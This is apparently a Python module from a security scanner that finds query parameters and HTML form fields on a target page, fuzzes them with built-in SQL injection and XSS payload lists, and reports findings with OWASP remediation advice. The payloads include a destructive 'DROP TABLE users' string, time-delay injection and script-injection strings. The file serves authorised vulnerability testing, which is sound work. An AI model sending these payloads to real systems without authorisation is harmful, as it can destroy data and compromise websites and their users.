"""
SQLi / XSS injection engine.

Strategy
--------
1. Fetch the target URL and discover all injectable surfaces:
   - Query-string parameters
   - HTML form fields (GET and POST)
2. Fuzz each surface with payloads loaded from the `payloads/` directory.
3. Analyse the response for indicators of successful injection.
4. Emit a Finding for every confirmed or likely-vulnerable surface.
"""

from __future__ import annotations

import re
import time
import urllib.parse
from pathlib import Path
from typing import Any

import requests
from requests import Response, Session

from worker.scanners.base import BaseScanner, Severity

# ---------------------------------------------------------------------------
# Payload loader
# ---------------------------------------------------------------------------

PAYLOAD_DIR = Path(__file__).parent / "payloads"

_DEFAULT_SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "\" OR \"1\"=\"1",
    "1; DROP TABLE users--",
    "1' AND SLEEP(3)--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "admin'--",
    "' OR 1=1--",
    "' OR 'x'='x",
]

_DEFAULT_XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "'\"><script>alert(1)</script>",
    "<svg/onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    '"><img src=x onerror=alert(document.domain)>',
    "<iframe src=\"javascript:alert('xss')\">",
]

# SQLi error patterns that indicate unhandled DB exceptions
_SQLI_ERROR_PATTERNS: list[re.Pattern[str]] = [
    re.compile(p, re.IGNORECASE)
    for p in [
        r"you have an error in your sql syntax",
        r"warning: mysql",
        r"unclosed quotation mark",
        r"quoted string not properly terminated",
        r"pg::syntaxerror",
        r"sqlite3::exception",
        r"ora-\d{5}",                    # Oracle errors
        r"microsoft ole db provider for sql server",
        r"odbc sql server driver",
        r"syntax error.*sql",
        r"invalid query",
        r"unexpected end of sql command",
    ]
]


def _load_payload_file(filename: str) -> list[str]:
    path = PAYLOAD_DIR / filename
    if path.exists():
        return [line.strip() for line in path.read_text().splitlines() if line.strip()]
    return []


def _get_sqli_payloads() -> list[str]:
    file_payloads = _load_payload_file("sqli.txt")
    return file_payloads if file_payloads else _DEFAULT_SQLI_PAYLOADS


def _get_xss_payloads() -> list[str]:
    file_payloads = _load_payload_file("xss.txt")
    return file_payloads if file_payloads else _DEFAULT_XSS_PAYLOADS


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _build_session(timeout: int) -> Session:
    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": "SecurityScanner/1.0 (Authorised pentest)",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        }
    )
    session.timeout = timeout  # type: ignore[attr-defined]  # stored for later use
    return session


def _safe_get(session: Session, url: str, timeout: int, **kwargs: Any) -> Response | None:
    try:
        return session.get(url, timeout=timeout, allow_redirects=True, **kwargs)
    except requests.RequestException:
        return None


def _safe_post(
    session: Session, url: str, data: dict[str, str], timeout: int
) -> Response | None:
    try:
        return session.post(url, data=data, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return None


def _extract_forms(html: str, base_url: str) -> list[dict[str, Any]]:
    """Very lightweight form extractor — no external HTML parser dependency."""
    forms: list[dict[str, Any]] = []
    for form_match in re.finditer(
        r"<form(?P<attrs>[^>]*)>(?P<body>.*?)</form>",
        html,
        re.IGNORECASE | re.DOTALL,
    ):
        attrs_str = form_match.group("attrs")
        body = form_match.group("body")

        action_match = re.search(r'action=["\']?([^"\'>\s]+)', attrs_str, re.IGNORECASE)
        method_match = re.search(r'method=["\']?(get|post)', attrs_str, re.IGNORECASE)

        action = action_match.group(1) if action_match else base_url
        if action.startswith("/"):
            parsed = urllib.parse.urlparse(base_url)
            action = f"{parsed.scheme}://{parsed.netloc}{action}"
        elif not action.startswith("http"):
            action = urllib.parse.urljoin(base_url, action)

        method = (method_match.group(1).upper() if method_match else "GET")

        inputs: dict[str, str] = {}
        for inp in re.finditer(
            r'<input[^>]+name=["\']?([^"\'>\s]+)["\']?', body, re.IGNORECASE
        ):
            inputs[inp.group(1)] = "test"

        for textarea in re.finditer(
            r'<textarea[^>]+name=["\']?([^"\'>\s]+)["\']?', body, re.IGNORECASE
        ):
            inputs[textarea.group(1)] = "test"

        if inputs:
            forms.append({"action": action, "method": method, "inputs": inputs})

    return forms


def _extract_query_params(url: str) -> dict[str, str]:
    parsed = urllib.parse.urlparse(url)
    return dict(urllib.parse.parse_qsl(parsed.query))


def _inject_param(url: str, param: str, payload: str) -> str:
    parsed = urllib.parse.urlparse(url)
    params = dict(urllib.parse.parse_qsl(parsed.query))
    params[param] = payload
    new_query = urllib.parse.urlencode(params)
    return parsed._replace(query=new_query).geturl()


def _has_sqli_error(text: str) -> bool:
    return any(p.search(text) for p in _SQLI_ERROR_PATTERNS)


def _has_xss_reflection(payload: str, text: str) -> bool:
    # Check if the raw payload (or a common variant) appears in the response
    return payload in text or urllib.parse.quote(payload) in text


# ---------------------------------------------------------------------------
# Scanner
# ---------------------------------------------------------------------------


class SQLiXSSScanner(BaseScanner):
    """
    Payload injection scanner for SQL injection and reflected XSS.

    Options
    -------
    timeout : int
        HTTP request timeout in seconds (default 10).
    max_payloads : int
        Cap on payloads per type to avoid extremely long scans (default 20).
    check_sqli : bool
        Enable SQL injection checks (default True).
    check_xss : bool
        Enable XSS checks (default True).
    sleep_between_requests : float
        Pause between requests to be polite (default 0.1 s).
    """

    NAME = "sqli_xss"

    def run_scan(self) -> None:
        timeout: int = self._get_option("timeout", 10)
        max_payloads: int = self._get_option("max_payloads", 20)
        check_sqli: bool = self._get_option("check_sqli", True)
        check_xss: bool = self._get_option("check_xss", True)
        sleep: float = self._get_option("sleep_between_requests", 0.1)

        session = _build_session(timeout)
        sqli_payloads = _get_sqli_payloads()[:max_payloads]
        xss_payloads = _get_xss_payloads()[:max_payloads]

        # Step 1 — fetch base page
        base_response = _safe_get(session, self.target, timeout)
        if base_response is None:
            self._result.add_error(f"Could not reach target: {self.target}")
            return

        html = base_response.text

        # Step 2 — collect injectable surfaces
        query_params = _extract_query_params(self.target)
        forms = _extract_forms(html, self.target)

        self._result.metadata["forms_found"] = len(forms)
        self._result.metadata["query_params_found"] = len(query_params)
        self._log_info(
            "Discovered %d form(s) and %d query param(s)",
            len(forms),
            len(query_params),
        )

        # Step 3 — fuzz query-string parameters
        for param in query_params:
            if check_sqli:
                self._fuzz_sqli_param(session, param, sqli_payloads, timeout, sleep)
            if check_xss:
                self._fuzz_xss_param(session, param, xss_payloads, timeout, sleep)

        # Step 4 — fuzz form fields
        for form in forms:
            if check_sqli:
                self._fuzz_sqli_form(session, form, sqli_payloads, timeout, sleep)
            if check_xss:
                self._fuzz_xss_form(session, form, xss_payloads, timeout, sleep)

    # ------------------------------------------------------------------
    # SQLi helpers
    # ------------------------------------------------------------------

    def _fuzz_sqli_param(
        self,
        session: Session,
        param: str,
        payloads: list[str],
        timeout: int,
        sleep: float,
    ) -> None:
        for payload in payloads:
            url = _inject_param(self.target, param, payload)
            resp = _safe_get(session, url, timeout)
            time.sleep(sleep)
            if resp and _has_sqli_error(resp.text):
                self._add_finding(
                    title=f"SQL Injection in query parameter '{param}'",
                    severity=Severity.CRITICAL,
                    description=(
                        f"The parameter '{param}' reflects a database error when "
                        "injected with SQL metacharacters, indicating unsanitised input."
                    ),
                    evidence=f"Payload: {payload!r} → DB error detected in response",
                    remediation=(
                        "Use parameterised queries / prepared statements. "
                        "Never interpolate user input into SQL strings."
                    ),
                    references=[
                        "https://owasp.org/www-community/attacks/SQL_Injection",
                        "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
                    ],
                    raw_output={"url": url, "param": param, "payload": payload},
                )
                return  # one finding per param is enough

    def _fuzz_sqli_form(
        self,
        session: Session,
        form: dict[str, Any],
        payloads: list[str],
        timeout: int,
        sleep: float,
    ) -> None:
        for field_name in form["inputs"]:
            for payload in payloads:
                data = {**form["inputs"], field_name: payload}
                if form["method"] == "POST":
                    resp = _safe_post(session, form["action"], data, timeout)
                else:
                    resp = _safe_get(
                        session,
                        form["action"],
                        timeout,
                        params=data,
                    )
                time.sleep(sleep)
                if resp and _has_sqli_error(resp.text):
                    self._add_finding(
                        title=f"SQL Injection in form field '{field_name}'",
                        severity=Severity.CRITICAL,
                        description=(
                            f"Form field '{field_name}' at {form['action']} triggers "
                            "a database error when injected with SQL metacharacters."
                        ),
                        evidence=f"Payload: {payload!r} → DB error in response",
                        remediation="Use parameterised queries and input validation.",
                        references=[
                            "https://owasp.org/www-community/attacks/SQL_Injection"
                        ],
                        raw_output={
                            "form_action": form["action"],
                            "method": form["method"],
                            "field": field_name,
                            "payload": payload,
                        },
                    )
                    break  # one finding per field

    # ------------------------------------------------------------------
    # XSS helpers
    # ------------------------------------------------------------------

    def _fuzz_xss_param(
        self,
        session: Session,
        param: str,
        payloads: list[str],
        timeout: int,
        sleep: float,
    ) -> None:
        for payload in payloads:
            url = _inject_param(self.target, param, payload)
            resp = _safe_get(session, url, timeout)
            time.sleep(sleep)
            if resp and _has_xss_reflection(payload, resp.text):
                self._add_finding(
                    title=f"Reflected XSS in query parameter '{param}'",
                    severity=Severity.HIGH,
                    description=(
                        f"Parameter '{param}' reflects unsanitised input back into "
                        "the HTML response, enabling reflected cross-site scripting."
                    ),
                    evidence=f"Payload {payload!r} found verbatim in response body",
                    remediation=(
                        "HTML-encode all output. Apply a strict Content-Security-Policy. "
                        "Use framework-level auto-escaping."
                    ),
                    references=[
                        "https://owasp.org/www-community/attacks/xss/",
                        "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
                    ],
                    raw_output={"url": url, "param": param, "payload": payload},
                )
                return

    def _fuzz_xss_form(
        self,
        session: Session,
        form: dict[str, Any],
        payloads: list[str],
        timeout: int,
        sleep: float,
    ) -> None:
        for field_name in form["inputs"]:
            for payload in payloads:
                data = {**form["inputs"], field_name: payload}
                if form["method"] == "POST":
                    resp = _safe_post(session, form["action"], data, timeout)
                else:
                    resp = _safe_get(
                        session,
                        form["action"],
                        timeout,
                        params=data,
                    )
                time.sleep(sleep)
                if resp and _has_xss_reflection(payload, resp.text):
                    self._add_finding(
                        title=f"Reflected XSS in form field '{field_name}'",
                        severity=Severity.HIGH,
                        description=(
                            f"Form field '{field_name}' at {form['action']} reflects "
                            "unsanitised input into the HTML response."
                        ),
                        evidence=f"Payload {payload!r} found verbatim in response body",
                        remediation="HTML-encode all output and apply CSP headers.",
                        references=[
                            "https://owasp.org/www-community/attacks/xss/"
                        ],
                        raw_output={
                            "form_action": form["action"],
                            "method": form["method"],
                            "field": field_name,
                            "payload": payload,
                        },
                    )
                    break
